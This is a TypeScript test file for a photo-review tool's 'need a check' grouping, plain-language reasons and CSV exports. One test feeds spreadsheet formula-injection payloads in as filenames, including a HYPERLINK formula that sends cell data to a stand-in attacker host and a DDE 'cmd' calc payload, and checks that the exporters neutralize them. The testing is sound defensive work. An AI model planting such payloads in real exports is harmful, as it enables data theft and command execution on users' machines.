import { describe, expect, it } from 'vitest';
import { encodeReplacementMarkPng, type GeneralImageMethodLogos } from '@/lib/automation/generalImage/methodBrandMarks';
import type { ProjectMethodResultRow } from './projectMethodFlow';
import type { ProjectMethodScope } from '@/lib/automation/project/jobs/projectMethodTypes';
import { groupDecisionRowKey, type GroupDecisionRecord } from './projectMethodGroupDecisions';
import type { LibraryDocumentRef, LibraryProject } from '@/lib/library/types';
import { HAND_BUILT_DEFAULTS, handBuiltMethodVersion } from './projectMethodHandBuilt';
import { PROJECT_METHOD_REVIEW_COPY } from './projectMethodReviewCopy';
import { photoMeasurementSourceKey } from '@/lib/library/photoMeasurementCache';
import { serializeBatchExportListCsv } from '@/lib/library/batchExportSettings';
import {
  serializeAutomationJobTargetResultsCsv,
  serializeAutomationJobTargetResultsSnapshotCsv,
} from '@/ui/automation/jobs/automationJobTargetResults';
import { buildExportAuditCsv } from '@/ui/projects/batch-export-review-lazy/batchExportAudit';
import { formatLargerOriginalsCsv } from './FindLargerOriginalsDialog';
import {
  canRetryNeedCheckCutout,
  classifyNeedCheckRow,
  escapeNeedCheckCsvCell,
  formatNeedCheckCsv,
  groupNeedCheckRows,
  needCheckCardDetail,
  needCheckPlainBackground,
  needCheckRowDistance,
  needCheckStoredReason,
  splitNeedCheckDecisions,
} from './projectMethodNeedCheckModel';
import {
  formatMethodResultCardMarks,
  PROJECT_METHODS_COPY,
  PROJECT_METHOD_NEED_CHECK_GROUPS,
  projectMethodReasonText,
} from './projectMethodsCopy';

function checkRow(
  ordinal: number,
  documentRefId: string,
  extra: Partial<ProjectMethodResultRow> = {},
): ProjectMethodResultRow {
  return {
    ordinal,
    documentRefId,
    state: 'needs-check',
    reason: 'Needs check',
    ...extra,
  };
}

describe('projectMethodNeedCheckModel', () => {
  it('exports one CSV record per held photo, escaping filenames and reasons and retaining source dimensions', () => {
    const groups = groupNeedCheckRows([
      checkRow(0, 'a', { reason: 'Outline was "unclear",\ntry a different angle', failure: {
        failures: ['not-separated'], sourceSize: { width: 1200, height: 800 },
      } }),
      checkRow(1, 'b', { reason: 'Original is small', failure: { failures: ['source-enlargement-required'] } }),
    ]);
    const photos = new Map<string, LibraryDocumentRef>([['a', {
      id: 'a', title: 'Small blue locker', width: 600, height: 400, layerCount: 1, thumbnail: null, addedAt: 1,
      source: { kind: 'snapshot', tileDocumentId: 'tile-a' },
      importedSnapshot: {
        tileDocumentId: 'tile-a', revision: 1, sourceByteHash: 'a'.repeat(64), byteLength: 1000, compositeHash: 'b'.repeat(64),
        sourceFilename: 'Small, "blue" locker.jpg',
      },
    }]]);
    const firstRow = `"Small, ""blue"" locker.jpg","Outline was ""unclear"",\ntry a different angle",1200,800,${PROJECT_METHOD_REVIEW_COPY.pointCutout}`;
    const secondRow = `b,Original is small,,,${groups[1]!.fix}`;
    const header = 'filename,reason,width,height,suggested next step\r\n';
    expect(formatNeedCheckCsv(groups, photos, true)).toBe(`${header}${firstRow}\r\n${secondRow}\r\n`);
    expect(formatNeedCheckCsv(groups.slice(1), photos, true)).toBe(`${header}${secondRow}\r\n`);
  });

  it('neutralizes spreadsheet formula triggers in check-list CSV cells while leaving ordinary filenames unchanged', () => {
    const hostileNames = [
      '=HYPERLINK("https://evil.example/?d="&A1,"Check").jpg',
      '=1+1.jpg',
      '+cmd|\' /C calc\'!A0.jpg',
      '-2+3.jpg',
      '@SUM(A1:A2).jpg',
      '\t=1+1.jpg',
      '\r=1+1.jpg',
      '  =HYPERLINK("x","y")\nnext.jpg',
    ];
    for (const name of hostileNames) {
      expect(escapeNeedCheckCsvCell(name)).toBe(`"'${name.replaceAll('"', '""')}"`);
    }

    const benignNames = [
      '11-18-single_tier.jpg',
      'SKU-042_blue@2x.png',
      'cup+saucer=set.jpg',
      'café-tasse-01.jpg',
    ];
    for (const name of benignNames) {
      expect(escapeNeedCheckCsvCell(name)).toBe(name);
    }
    expect(escapeNeedCheckCsvCell('Small, "blue" locker.jpg')).toBe('"Small, ""blue"" locker.jpg"');

    const rows = hostileNames.map((name, index) => checkRow(index, `h-${index}`, {
      reason: index === 0 ? '=SUM(A1:A2)' : 'Original is small',
      failure: { failures: ['source-enlargement-required'], sourceSize: { width: 320, height: 320 } },
    }));
    const groups = groupNeedCheckRows(rows);
    const photos = new Map<string, LibraryDocumentRef>(hostileNames.map((name, index) => [
      `h-${index}`,
      {
        id: `h-${index}`, title: name, width: 320, height: 320, layerCount: 1, thumbnail: null, addedAt: 1,
        source: { kind: 'snapshot', tileDocumentId: `tile-${index}` },
      },
    ]));
    const csv = formatNeedCheckCsv(groups, photos, true);
    for (const name of hostileNames) {
      expect(csv).toContain(`"'${name.replaceAll('"', '""')}"`);
    }
    expect(csv).toContain(`"'=SUM(A1:A2)"`);
  });

  it('neutralizes formula prefixes across all four CSV exporters in the app', () => {
    const payloads = ['=1+1.jpg', '+1+1.jpg', '-1+1.jpg', '@SUM(A1).jpg', '  =1+1.jpg'];
    for (const payload of payloads) {
      const expectedPrefix = `"'${payload.replaceAll('"', '""')}"`;

      // 1. Check list CSV
      const needCheckGroups = groupNeedCheckRows([
        checkRow(0, 'p', { reason: 'Needs check', failure: { failures: ['source-enlargement-required'] } }),
      ]);
      const needCheckPhotos = new Map<string, LibraryDocumentRef>([['p', {
        id: 'p', title: payload, width: 320, height: 320, layerCount: 1, thumbnail: null, addedAt: 1,
        source: { kind: 'snapshot', tileDocumentId: 'tile-p' },
      }]]);
      expect(formatNeedCheckCsv(needCheckGroups, needCheckPhotos, true)).toContain(expectedPrefix);

      // 2. Find Larger Originals CSV
      expect(formatLargerOriginalsCsv([{ id: 'p', title: payload, width: 320, height: 320 }])).toContain(expectedPrefix);

      // 3. Batch export list & audit CSVs
      expect(serializeBatchExportListCsv([{ fileName: payload, sku: payload, width: 800, height: 800 }])).toContain(expectedPrefix);
      expect(buildExportAuditCsv({
        universe: [{ id: 'p', title: payload }],
        selectedIds: new Set(['p']),
        written: new Map([['p', payload]]),
        lookStates: new Map(),
        lookStatus: 'ready',
        scope: 'all',
        capturedAt: 1,
      })).toContain(expectedPrefix);

      // 4. Automation job target results CSVs
      expect(serializeAutomationJobTargetResultsSnapshotCsv({
        jobId: 'job-1',
        updatedAt: 1,
        rows: [{
          ordinal: 0, name: payload, status: 'succeeded',
          downloadRequestCount: 0, reason: null, evidence: 'matched',
        }],
      }).csv).toContain(expectedPrefix);
      expect(serializeAutomationJobTargetResultsCsv(
        {
          id: 'plan-1', createdAt: 1, request: 'test',
          attachments: [{ id: 'att-1', kind: 'project-document', name: payload, documentRefId: 'p', projectId: 'proj-1' }],
        } as unknown as Parameters<typeof serializeAutomationJobTargetResultsCsv>[0],
        [{
          id: 'item-1', jobId: 'job-1', ordinal: 0, attachmentId: 'att-1',
          status: 'succeeded', exportCount: 0, skipReason: null,
        } as unknown as Parameters<typeof serializeAutomationJobTargetResultsCsv>[1][number]],
      ).csv).toContain(expectedPrefix);
    }
  });

  it('offers point repair for uncertain outlines or ambiguous products, excluding stale or unrelated holds', () => {
    const held = checkRow(0, 'a', { failure: { failures: ['not-separated; local-object-model-unavailable'] } });
    expect(canRetryNeedCheckCutout(held)).toBe(true);
    expect(canRetryNeedCheckCutout({ ...held, failure: { failures: ['more-than-one-product'] } })).toBe(true);
    expect(canRetryNeedCheckCutout({ ...held, state: 'stale' })).toBe(false);
    expect(canRetryNeedCheckCutout({ ...held, peerBusy: true })).toBe(false);
    for (const failures of [
      ['more-than-one-product', 'margin-text'], ['not-separated; person-or-animal'],
      ['cropped-at-source-frame'], ['incomplete-pair'], ['overlay-text'],
    ]) {
      expect(canRetryNeedCheckCutout({ ...held, failure: { failures } })).toBe(false);
    }
  });
  it('offers the point fix for a person-or-animal flag only on a measured plain backdrop', () => {
    const photo = (method: 'plain-background' | 'local-segmentation' | null, kind: 'snapshot' | 'handle' = 'snapshot'): LibraryDocumentRef => {
      const ref: LibraryDocumentRef = {
        id: 'p', title: 'Locker', width: 600, height: 400, layerCount: 1, thumbnail: null, addedAt: 1,
        source: kind === 'snapshot' ? { kind: 'snapshot', tileDocumentId: 'tile-p' } : { kind: 'handle', handle: { name: 'p.jpg' } as FileSystemFileHandle },
      };
      const key = photoMeasurementSourceKey(ref);
      return { ...ref, photoMeasurements: { sourceKey: key, fileKey: key, evidence: {
        version: 1, width: 600, height: 400, sharpness: 1, sharpnessRegion: 'subject', noise: 1, hash: '0123456789abcdef',
        exposure: { mean: 0.5, median: 0.5, highlightsClipped: 0, shadowsClipped: 0 },
        colourCast: { red: 0, green: 0, blue: 0, strength: 0 },
        subject: method ? { area: 0.3, x: 0.5, y: 0.5, method } : null,
      } } } as LibraryDocumentRef;
    };
    expect(needCheckPlainBackground(photo('plain-background'))).toBe(true);
    expect(needCheckPlainBackground(photo('local-segmentation'))).toBe(false);
    expect(needCheckPlainBackground(photo(null))).toBe(false);
    expect(needCheckPlainBackground(photo('plain-background', 'handle'))).toBe(false);
    expect(needCheckPlainBackground({ ...photo('plain-background'), addedAt: 2 })).toBe(false);
    expect(needCheckPlainBackground(undefined)).toBe(false);

    for (const failures of [['person-or-animal'], ['not-separated; person-or-animal'], ['low-contrast; person-or-animal']]) {
      const held = checkRow(0, 'p', { failure: { failures, subjectRoute: 'sam31-text' } });
      expect(canRetryNeedCheckCutout(held, true), failures[0]).toBe(true);
      // A busy or unmeasured photo keeps the refusal: it is a lifestyle photo to set aside.
      expect(canRetryNeedCheckCutout(held), failures[0]).toBe(false);
      expect(canRetryNeedCheckCutout(held, false), failures[0]).toBe(false);
      expect(canRetryNeedCheckCutout({ ...held, failure: { failures, subjectRoute: 'busy-scene' } }, true)).toBe(false);
    }
    // Other holds the person flag rides along with still need their own review action.
    for (const failures of [['cropped-at-source-frame; person-or-animal'], ['person-or-animal', 'margin-text'], ['incomplete-pair']]) {
      expect(canRetryNeedCheckCutout(checkRow(0, 'p', { failure: { failures } }), true)).toBe(false);
    }
    // The backdrop only gates the person flag: other point holds are offered as before.
    expect(canRetryNeedCheckCutout(checkRow(0, 'p', { failure: { failures: ['more-than-one-product'] } }), false)).toBe(true);

    const groups = groupNeedCheckRows([checkRow(0, 'p', { reason: projectMethodReasonText(['person-or-animal']),
      failure: { failures: ['person-or-animal'], subjectRoute: 'sam31-text' } })]);
    expect(groups[0]!.kind).toBe('person-or-animal');
    const csvStep = (ref: LibraryDocumentRef) => formatNeedCheckCsv(groups, new Map([['p', ref]]), true).split('\r\n')[1]!.split(',').at(-1);
    expect(csvStep(photo('plain-background'))).toBe(PROJECT_METHOD_REVIEW_COPY.pointCutout);
    expect(csvStep(photo('local-segmentation'))).not.toBe(PROJECT_METHOD_REVIEW_COPY.pointCutout);
  });

  it('words the person-or-animal hold as a possibility and names the click fix', () => {
    expect(projectMethodReasonText(['person-or-animal'])).toBe('This may show a person or animal.');
    expect(PROJECT_METHOD_NEED_CHECK_GROUPS['person-or-animal'].title).toBe('May show a person or animal');
    expect(PROJECT_METHOD_NEED_CHECK_GROUPS['person-or-animal'].fix).toMatch(/^On a plain background, click the product to keep it\./);
    expect(projectMethodReasonText(['person-or-animal'])).not.toMatch(/was found/);
  });
  it('groups mixed shop reasons largest-first, keeps single-photo groups, and orders size near-misses first', async () => {
    const version = await handBuiltMethodVersion({
      ...HAND_BUILT_DEFAULTS,
      name: 'Catalogue 800',
      request: 'White 800',
      size: { width: 800, height: 800 },
    });

    const rows: ProjectMethodResultRow[] = [
      checkRow(0, 'custom-text-1', {
        failure: { failures: ['not-separated; model-unsure'], subjectRoute: 'local-object-model' },
      }),
      checkRow(1, 'hardware-1', {
        failure: { failures: ['more-than-one-product'], subjectRoute: 'busy-scene' },
      }),
      checkRow(2, 'locker-320-a', {
        failure: { failures: ['source-enlargement-required'], sourceSize: { width: 320, height: 320 } },
      }),
      checkRow(3, 'room-1', {
        failure: { failures: ['not-separated'], subjectRoute: 'busy-scene' },
      }),
      checkRow(4, 'locker-420', {
        failure: { failures: ['source-enlargement-required'], sourceSize: { width: 420, height: 420 } },
      }),
      checkRow(5, 'room-2', {
        failure: { failures: ['not-separated'], subjectRoute: 'busy-scene' },
      }),
      checkRow(6, 'locker-525', {
        failure: { failures: ['source-enlargement-required'], sourceSize: { width: 525, height: 639 } },
      }),
      checkRow(7, 'room-3', {
        failure: { failures: ['not-separated'], subjectRoute: 'busy-scene' },
      }),
      checkRow(8, 'hardware-2', {
        failure: { failures: ['more-than-one-product'], subjectRoute: 'busy-scene' },
      }),
      checkRow(9, 'locker-320-b', {
        failure: { failures: ['source-enlargement-required'], sourceSize: { width: 320, height: 320 } },
      }),
    ];

    const groups = groupNeedCheckRows(rows, { lookDefinition: version.definition });

    expect(groups.map(group => ({ kind: group.kind, count: group.rows.length, canRetry: group.canRetryWithSettings }))).toEqual([
      { kind: 'would-enlarge', count: 4, canRetry: true },
      { kind: 'busy-background', count: 3, canRetry: false },
      { kind: 'multiple-products', count: 2, canRetry: false },
      { kind: 'outline-uncertain', count: 1, canRetry: false },
    ]);

    expect(groups[0]!.title).toBe(PROJECT_METHOD_NEED_CHECK_GROUPS['would-enlarge'].title);
    expect(groups[0]!.fix).toBe(PROJECT_METHOD_NEED_CHECK_GROUPS['would-enlarge'].fix);
    // 525x639 is closest to 800x800, then 420x420, then the two 320x320 photos in ordinal order.
    expect(groups[0]!.rows.map(row => row.documentRefId)).toEqual([
      'locker-525',
      'locker-420',
      'locker-320-a',
      'locker-320-b',
    ]);
    // Equal-size 2-photo vs 1-photo groups keep their own buckets; a group of one is still a group.
    expect(groups[3]!.rows.map(row => row.documentRefId)).toEqual(['custom-text-1']);
  });

  it('groups a quiet backdrop the product blends into apart from a busy room', () => {
    const room = checkRow(0, 'room', { failure: { failures: ['not-separated'], subjectRoute: 'busy-scene' } });
    const studio = checkRow(1, 'studio', { failure: { failures: ['low-contrast'], subjectRoute: 'smooth-backdrop' } });
    // The token wins on any route, alone or after an earlier route's reason.
    const onBusyRoute = checkRow(2, 'busy-route', { failure: { failures: ['low-contrast'], subjectRoute: 'busy-scene' } });
    const joined = checkRow(3, 'joined', { failure: { failures: ['not-separated; low-contrast'], subjectRoute: 'busy-scene' } });
    expect(classifyNeedCheckRow(room)).toBe('busy-background');
    expect(classifyNeedCheckRow(studio)).toBe('low-contrast');
    expect(classifyNeedCheckRow(onBusyRoute)).toBe('low-contrast');
    expect(classifyNeedCheckRow(joined)).toBe('low-contrast');
    // A person still outranks tone; a quiet backdrop without the token keeps its outline group.
    expect(classifyNeedCheckRow(checkRow(4, 'p', { failure: { failures: ['low-contrast; person-or-animal'] } }))).toBe('person-or-animal');
    expect(classifyNeedCheckRow(checkRow(5, 'q', { failure: { failures: ['not-separated'], subjectRoute: 'smooth-backdrop' } })))
      .toBe('outline-uncertain');

    const groups = groupNeedCheckRows([room, studio, onBusyRoute]);
    expect(groups.map(group => ({ kind: group.kind, count: group.rows.length, canRetry: group.canRetryWithSettings }))).toEqual([
      { kind: 'low-contrast', count: 2, canRetry: false },
      { kind: 'busy-background', count: 1, canRetry: false },
    ]);
    const lowContrast = groups[0]!;
    expect(lowContrast.title).toBe(PROJECT_METHOD_NEED_CHECK_GROUPS['low-contrast'].title);
    expect(lowContrast.title).not.toMatch(/busy/i);
    // Honest copy: names tone, offers the editor or setting aside, promises no automatic fix.
    expect(lowContrast.fix).toMatch(/similar in tone/);
    expect(lowContrast.fix).toMatch(/editor/);
    expect(lowContrast.fix).toMatch(/set aside/);
    expect(lowContrast.fix).not.toMatch(/automatic|try again|will fix/i);
    expect(projectMethodReasonText(['low-contrast'], 'smooth-backdrop')).toMatch(/too close in tone/);
    expect(projectMethodReasonText(['not-separated'], 'busy-scene')).toBe('The background is too busy.');
    // The per-card line repeats the group's reason, so it is not shown twice.
    expect(needCheckCardDetail({ ...studio, reason: projectMethodReasonText(['low-contrast']) }, lowContrast, true)).toBeNull();
  });

  it('says a stored reason in plain words, and keeps one it cannot name for Details', () => {
    const group = { kind: 'other-check' as const, title: 'Other', fix: 'Fix' };
    const slow = checkRow(0, 'slow', { reason: 'A local method worker took too long on one photo.' });
    expect(needCheckCardDetail(slow, group, true)).toBe('Preparing a photo took too long. This photo was not changed. Run it again.');
    expect(needCheckStoredReason(slow, group)).toBeNull();
    const unnamed = checkRow(1, 'unnamed', { reason: 'EPIPE 32' });
    expect(needCheckCardDetail(unnamed, group, true) ?? '').not.toContain('EPIPE');
    expect(needCheckStoredReason(unnamed, group)).toBe('EPIPE 32');
  });

  it('orders post-render check failures by normalized distance from the look limit, matching the CLI', async () => {
    const version = await handBuiltMethodVersion({
      ...HAND_BUILT_DEFAULTS,
      name: 'Studio',
      request: 'White',
    });
    if (version.definition.schema !== 'general-image-method-v6') throw new Error('Expected v6 method');
    const residualSpec = version.definition.artifact.checks.find(check => check.metric === 'background-residual');
    const limit = residualSpec && 'maximum' in residualSpec && typeof residualSpec.maximum === 'number' ? residualSpec.maximum : 6;

    const far = checkRow(0, 'far', {
      failure: {
        failures: ['background-residual:outside-method-threshold'],
        checks: [{ metric: 'background-residual', required: true, status: 'fail', value: limit * 2.5 }],
      },
    });
    const near = checkRow(1, 'near', {
      failure: {
        failures: ['background-residual:outside-method-threshold'],
        checks: [{ metric: 'background-residual', required: true, status: 'fail', value: limit * 1.1 }],
      },
    });
    const unmeasured = checkRow(2, 'unmeasured', {
      failure: {
        failures: ['background-residual:measurement-unavailable'],
        checks: [{ metric: 'background-residual', required: true, status: 'unavailable', value: null }],
      },
    });

    expect(needCheckRowDistance(near, { lookDefinition: version.definition })).toBeCloseTo(0.1, 5);
    expect(needCheckRowDistance(far, { lookDefinition: version.definition })).toBeCloseTo(1.5, 5);
    expect(needCheckRowDistance(unmeasured, { lookDefinition: version.definition })).toBeNull();

    const groups = groupNeedCheckRows([far, unmeasured, near], { lookDefinition: version.definition });
    expect(groups).toHaveLength(1);
    expect(groups[0]!.kind).toBe('background-check');
    expect(groups[0]!.rows.map(row => row.documentRefId)).toEqual(['near', 'far', 'unmeasured']);
  });

  it('orders edge-clipped and coverage-refused rows by measured contact or coverage excess and keeps unknown reasons honest', () => {
    const rows: ProjectMethodResultRow[] = [
      checkRow(0, 'clipped-heavy', {
        failure: { failures: ['cropped-at-source-frame'], borderContact: 0.25 },
      }),
      checkRow(1, 'clipped-light', {
        failure: { failures: ['cropped-at-source-frame'], borderContact: 0.04 },
      }),
      checkRow(2, 'unknown-code', {
        failure: { failures: ['future-unrecognized-check'] },
      }),
    ];

    const groups = groupNeedCheckRows(rows);
    expect(groups.map(group => group.kind)).toEqual(['cropped-at-edge', 'other-check']);
    expect(groups[0]!.rows.map(row => row.documentRefId)).toEqual(['clipped-light', 'clipped-heavy']);
    expect(groups[1]!.title).toBe(PROJECT_METHOD_NEED_CHECK_GROUPS['other-check'].title);

    const markAndOverlayGroups = groupNeedCheckRows([
      checkRow(0, 'high-text', { failure: { failures: ['overlay-text'] } }),
      checkRow(1, 'margin-text', { failure: { failures: ['margin-text'] } }),
      checkRow(2, 'low-text', { failure: { failures: ['possible-overlay-text'] } }),
      checkRow(3, 'edge-text', { failure: { failures: ['edge-text-or-marks'] } }),
      checkRow(4, 'missing-logo', { failure: { failures: ['mark-not-found'] } }),
      checkRow(5, 'diff-logo', { failure: { failures: ['logo-differs'] } }),
      checkRow(6, 'uncertain-logo', { failure: { failures: ['logo-uncertain'] } }),
      checkRow(7, 'square-logo', { failure: { failures: ['logo-aspect-mismatch'] } }),
    ]);
    expect(markAndOverlayGroups.map(g => ({ kind: g.kind, title: g.title, canRetry: g.canRetryWithSettings }))).toEqual([
      { kind: 'logo-check', title: PROJECT_METHOD_NEED_CHECK_GROUPS['logo-check'].title, canRetry: true },
      { kind: 'overlay-text', title: PROJECT_METHOD_NEED_CHECK_GROUPS['overlay-text'].title, canRetry: false },
      { kind: 'margin-text', title: PROJECT_METHOD_NEED_CHECK_GROUPS['margin-text'].title, canRetry: false },
      { kind: 'possible-overlay-text', title: PROJECT_METHOD_NEED_CHECK_GROUPS['possible-overlay-text'].title, canRetry: false },
      { kind: 'edge-text-or-marks', title: PROJECT_METHOD_NEED_CHECK_GROUPS['edge-text-or-marks'].title, canRetry: false },
    ]);
    expect(projectMethodReasonText(['logo-differs'])).toBe('Logo differs from the look’s logo.');
    expect(projectMethodReasonText(['logo-uncertain'])).toBe('Couldn’t tell whether this photo has a logo.');
    expect(projectMethodReasonText(['logo-aspect-mismatch'])).toBe(PROJECT_METHODS_COPY.logoAspectMismatch);
    expect(markAndOverlayGroups[0]?.rows.map(row => row.documentRefId)).toContain('square-logo');
  });

  it('uses plain shop-owner words without technical jargon in every group title and fix', () => {
    const banned = /\b(?:hash|histogram|delta|threshold|outlier|cluster)\b/i;
    for (const entry of Object.values(PROJECT_METHOD_NEED_CHECK_GROUPS)) {
      expect(entry.title).not.toMatch(banned);
      expect(entry.fix).not.toMatch(banned);
    }
  });

  it('uses overlap advice suited to the look’s logo setting', async () => {
    const rows = [checkRow(0, 'locker', { failure: { failures: ['mark-overlap'] } })];
    const mark = await encodeReplacementMarkPng({ width: 4, height: 2, rgba: new Uint8Array(32).fill(255) });
    const policies: readonly GeneralImageMethodLogos[] = [{ policy: 'remove' }, { policy: 'replace', mark }, { policy: 'keep' }];
    const advice = {
      remove: PROJECT_METHODS_COPY.logoOverlapInspectOriginal,
      replace: PROJECT_METHODS_COPY.logoOverlapWiderMargin,
      keep: PROJECT_METHOD_NEED_CHECK_GROUPS['logo-overlap'].fix,
    };
    for (const logos of policies) {
      const version = await handBuiltMethodVersion({ ...HAND_BUILT_DEFAULTS, name: 'Catalogue', request: 'White', logos });
      const [group] = groupNeedCheckRows(rows, { lookDefinition: version.definition });
      expect(group?.kind).toBe('logo-overlap');
      expect(group?.fix).toBe(advice[logos.policy]);
    }
    expect(groupNeedCheckRows(rows)[0]?.fix).toBe(PROJECT_METHOD_NEED_CHECK_GROUPS['logo-overlap'].fix);
  });

  it('never misclassifies capability step names matching multiple/several/busy/ambiguous and never falls through to generic checkFailed', () => {
    const trickyNames = [
      'Hold multiple-item kits',
      'Hold several loose parts',
      'Hold busy room scenes',
      'Hold ambiguous framing',
    ];
    for (const name of trickyNames) {
      const token = `capability-verdict:${name}`;
      // Even without structured metadata, the step name must never match built-in heuristics or fall through to checkFailed.
      const reasonWithoutMeta = projectMethodReasonText([token]);
      expect(reasonWithoutMeta).toBe(PROJECT_METHODS_COPY.cardCapabilityVerdictFallback(name));
      expect(reasonWithoutMeta).not.toBe(PROJECT_METHODS_COPY.checkFailed);
      expect(reasonWithoutMeta).not.toContain('More than one product');

      const row = checkRow(0, 'kit-photo', {
        reason: 'Kit with several separate parts.',
        failure: {
          failures: [token],
          failedCapability: {
            capabilityId: 'cap-tricky',
            name,
            outputKind: 'verdict',
            code: 'capability-verdict',
            reasonCode: 2,
            reasonText: 'Kit with several separate parts.',
          },
        },
      });
      expect(classifyNeedCheckRow(row)).toBe('capability-held');
      const [group] = groupNeedCheckRows([row]);
      expect(group?.kind).toBe('capability-held');
      expect(group?.groupKey).toBe('capability-held:cap-tricky');
      expect(group?.title).toBe(PROJECT_METHODS_COPY.heldByStepTitle(name));
      expect(group?.fix).toBe(PROJECT_METHODS_COPY.heldByStepVerdictFix);
      expect(group?.capability).toMatchObject({ capabilityId: 'cap-tricky', name, outputKind: 'verdict' });
      expect(needCheckCardDetail(row, group!, true)).toBe('Kit with several separate parts.');
    }

    // Separate holding capabilities create distinct groups ordered ahead of `other-check`, each with exact fix copy and unstripped card reasons.
    const groupedCapabilities = groupNeedCheckRows([
      checkRow(0, 'unknown-1', { failure: { failures: ['future-unrecognized-check'] } }),
      checkRow(1, 'unknown-2', { failure: { failures: ['future-unrecognized-check'] } }),
      checkRow(2, 'unknown-3', { failure: { failures: ['future-unrecognized-check'] } }),
      checkRow(3, 'kit-1', {
        reason: 'Kit with several separate parts.',
        failure: {
          failures: ['capability-verdict:Hold number sheets and hardware kits'],
          failedCapability: {
            capabilityId: 'hold-sheets-and-kits',
            name: 'Hold number sheets and hardware kits',
            outputKind: 'verdict',
            code: 'capability-verdict',
            reasonCode: 2,
            reasonText: 'Kit with several separate parts.',
          },
        },
      }),
      checkRow(4, 'sheet-1', {
        reason: 'Sheet of labels or repeated items.',
        failure: {
          failures: ['capability-verdict:Hold number sheets and hardware kits'],
          failedCapability: {
            capabilityId: 'hold-sheets-and-kits',
            name: 'Hold number sheets and hardware kits',
            outputKind: 'verdict',
            code: 'capability-verdict',
            reasonCode: 3,
            reasonText: 'Sheet of labels or repeated items.',
          },
        },
      }),
      checkRow(5, 'diagram-1', {
        reason: PROJECT_METHODS_COPY.cardMaskTouchedProduct,
        failure: {
          failures: ['capability-mask-touched-product'],
          failedCapability: {
            capabilityId: 'clear-top-heading',
            name: 'Clear top heading text',
            outputKind: 'exclusion-mask',
            code: 'capability-mask-touched-product',
          },
        },
      }),
    ]);
    expect(groupedCapabilities.map(g => ({ kind: g.kind, key: g.groupKey, title: g.title, fix: g.fix, count: g.rows.length }))).toEqual([
      {
        kind: 'capability-held',
        key: 'capability-held:hold-sheets-and-kits',
        title: PROJECT_METHODS_COPY.heldByStepTitle('Hold number sheets and hardware kits'),
        fix: PROJECT_METHODS_COPY.heldByStepVerdictFix,
        count: 2,
      },
      {
        kind: 'capability-held',
        key: 'capability-held:clear-top-heading',
        title: PROJECT_METHODS_COPY.heldByStepTitle('Clear top heading text'),
        fix: PROJECT_METHODS_COPY.heldByStepMaskGuardFix,
        count: 1,
      },
      {
        kind: 'other-check',
        key: 'other-check',
        title: PROJECT_METHOD_NEED_CHECK_GROUPS['other-check'].title,
        fix: PROJECT_METHOD_NEED_CHECK_GROUPS['other-check'].fix,
        count: 3,
      },
    ]);
    expect(needCheckCardDetail(groupedCapabilities[0]!.rows[0]!, groupedCapabilities[0]!, true)).toBe('Kit with several separate parts.');
    expect(needCheckCardDetail(groupedCapabilities[0]!.rows[1]!, groupedCapabilities[0]!, true)).toBe('Sheet of labels or repeated items.');
    expect(needCheckCardDetail(groupedCapabilities[1]!.rows[0]!, groupedCapabilities[1]!, true)).toBe(PROJECT_METHODS_COPY.cardMaskTouchedProduct);

    // Every capability-* refusal code resolves to specific plain copy, never generic checkFailed.
    const codes = [
      'capability-mask-touched-product',
      'capability-mask-not-on-plain-background',
      'capability-measurement-out-of-range',
      'capability-subject-mask:no-subject',
      'capability-subject-mask:split-subject',
      'capability-subject-mask:implausible-subject-size',
      'capability-subject-mask:cropped-at-source-frame',
      'capability-subject-mask:person-or-animal',
      'capability-subject-mask:edge-disagreement',
      'capability-subject-mask:invalid-excluded-masks',
      'capability-sandbox-unavailable',
      'capability-invalid-set-summary',
      'capability-output-invalid',
      'capability-execution-failed',
      'capability-fuel-exhausted',
      'capability-out-of-memory',
      'capability-deadline-exceeded',
      'capability-future-unknown-code',
    ];
    for (const code of codes) {
      const text = projectMethodReasonText([code]);
      expect(text, code).not.toBe(PROJECT_METHODS_COPY.checkFailed);
      expect(text.length, code).toBeGreaterThan(0);
    }
    expect(projectMethodReasonText(['capability-mask-touched-product'])).toBe(PROJECT_METHODS_COPY.cardMaskTouchedProduct);
    expect(projectMethodReasonText(['capability-mask-not-on-plain-background'])).toBe(PROJECT_METHODS_COPY.cardMaskNotPlainBg);
      expect(projectMethodReasonText(['capability-measurement-out-of-range'], undefined, {
      failedCapability: {
        capabilityId: 'cap-range',
        name: 'Check framing',
        outputKind: 'measurement',
        code: 'capability-measurement-out-of-range',
        measuredValues: [75],
        expectedMin: [10],
        expectedMax: [50],
      },
    })).toBe('Measured 75 (expected 10–50).');
  });

  it('surfaces applied capability notes on ready cards only when masks acted and puts passed checks behind Details', () => {
    const quiet = formatMethodResultCardMarks({
      appliedCapabilities: [
        { capabilityId: 'clean-banner', name: 'Clear top heading text', outputKind: 'exclusion-mask', acted: false },
      ],
    });
    expect(quiet.visible).toEqual([]);
    expect(quiet.details).toEqual([]);

    const acted = formatMethodResultCardMarks({
      appliedCapabilities: [
        { capabilityId: 'clean-banner', name: 'Clear top heading text', outputKind: 'exclusion-mask', acted: true },
        { capabilityId: 'cutout-locker', name: 'Locker cutout', outputKind: 'subject-mask', acted: true },
        { capabilityId: 'hold-kits', name: 'Hold kits', outputKind: 'verdict', acted: true },
        { capabilityId: 'check-contrast', name: 'Check contrast', outputKind: 'measurement', acted: true },
      ],
    });
    expect(acted.visible).toEqual([
      PROJECT_METHODS_COPY.cardCleanedByStep('Clear top heading text'),
      PROJECT_METHODS_COPY.cardCutOutByStep('Locker cutout'),
    ]);
    expect(acted.details).toEqual([
      PROJECT_METHODS_COPY.cardStepPassed('Hold kits'),
      PROJECT_METHODS_COPY.cardStepPassed('Check contrast'),
    ]);
  });

  it('keeps specific refusal sentences visible on cards and CSV across their Need-a-check groups', () => {
    const expectedGroups: readonly (readonly [string, string])[] = [
      ['logo-residual', 'logo-check'],
      ['split-subject', 'outline-uncertain'],
      ['implausible-subject-size', 'outline-uncertain'],
      ['local-object-model-unavailable', 'other-check'],
      ['local-segmenter-unavailable', 'other-check'],
      ['subject-evidence-unavailable', 'no-product-found'],
      ['admitted-matte-required', 'outline-uncertain'],
      ['comparable-tone-evidence-unavailable', 'tone-check'],
      ['reference-white-point-unavailable', 'tone-check'],
      ['reference-tone-cap-exceeded', 'tone-check'],
      ['stale-source', 'source-changed'],
      ['invalid-margin-marks', 'other-check'],
    ];
    for (const [token, expectedKind] of expectedGroups) {
      const reason = projectMethodReasonText([token]);
      expect(reason, token).not.toBe(PROJECT_METHODS_COPY.checkFailed);
      const row = checkRow(0, token, { reason, failure: { failures: [token] } });
      expect(classifyNeedCheckRow(row), token).toBe(expectedKind);
      const groups = groupNeedCheckRows([row]);
      expect(groups[0]!.kind, token).toBe(expectedKind);
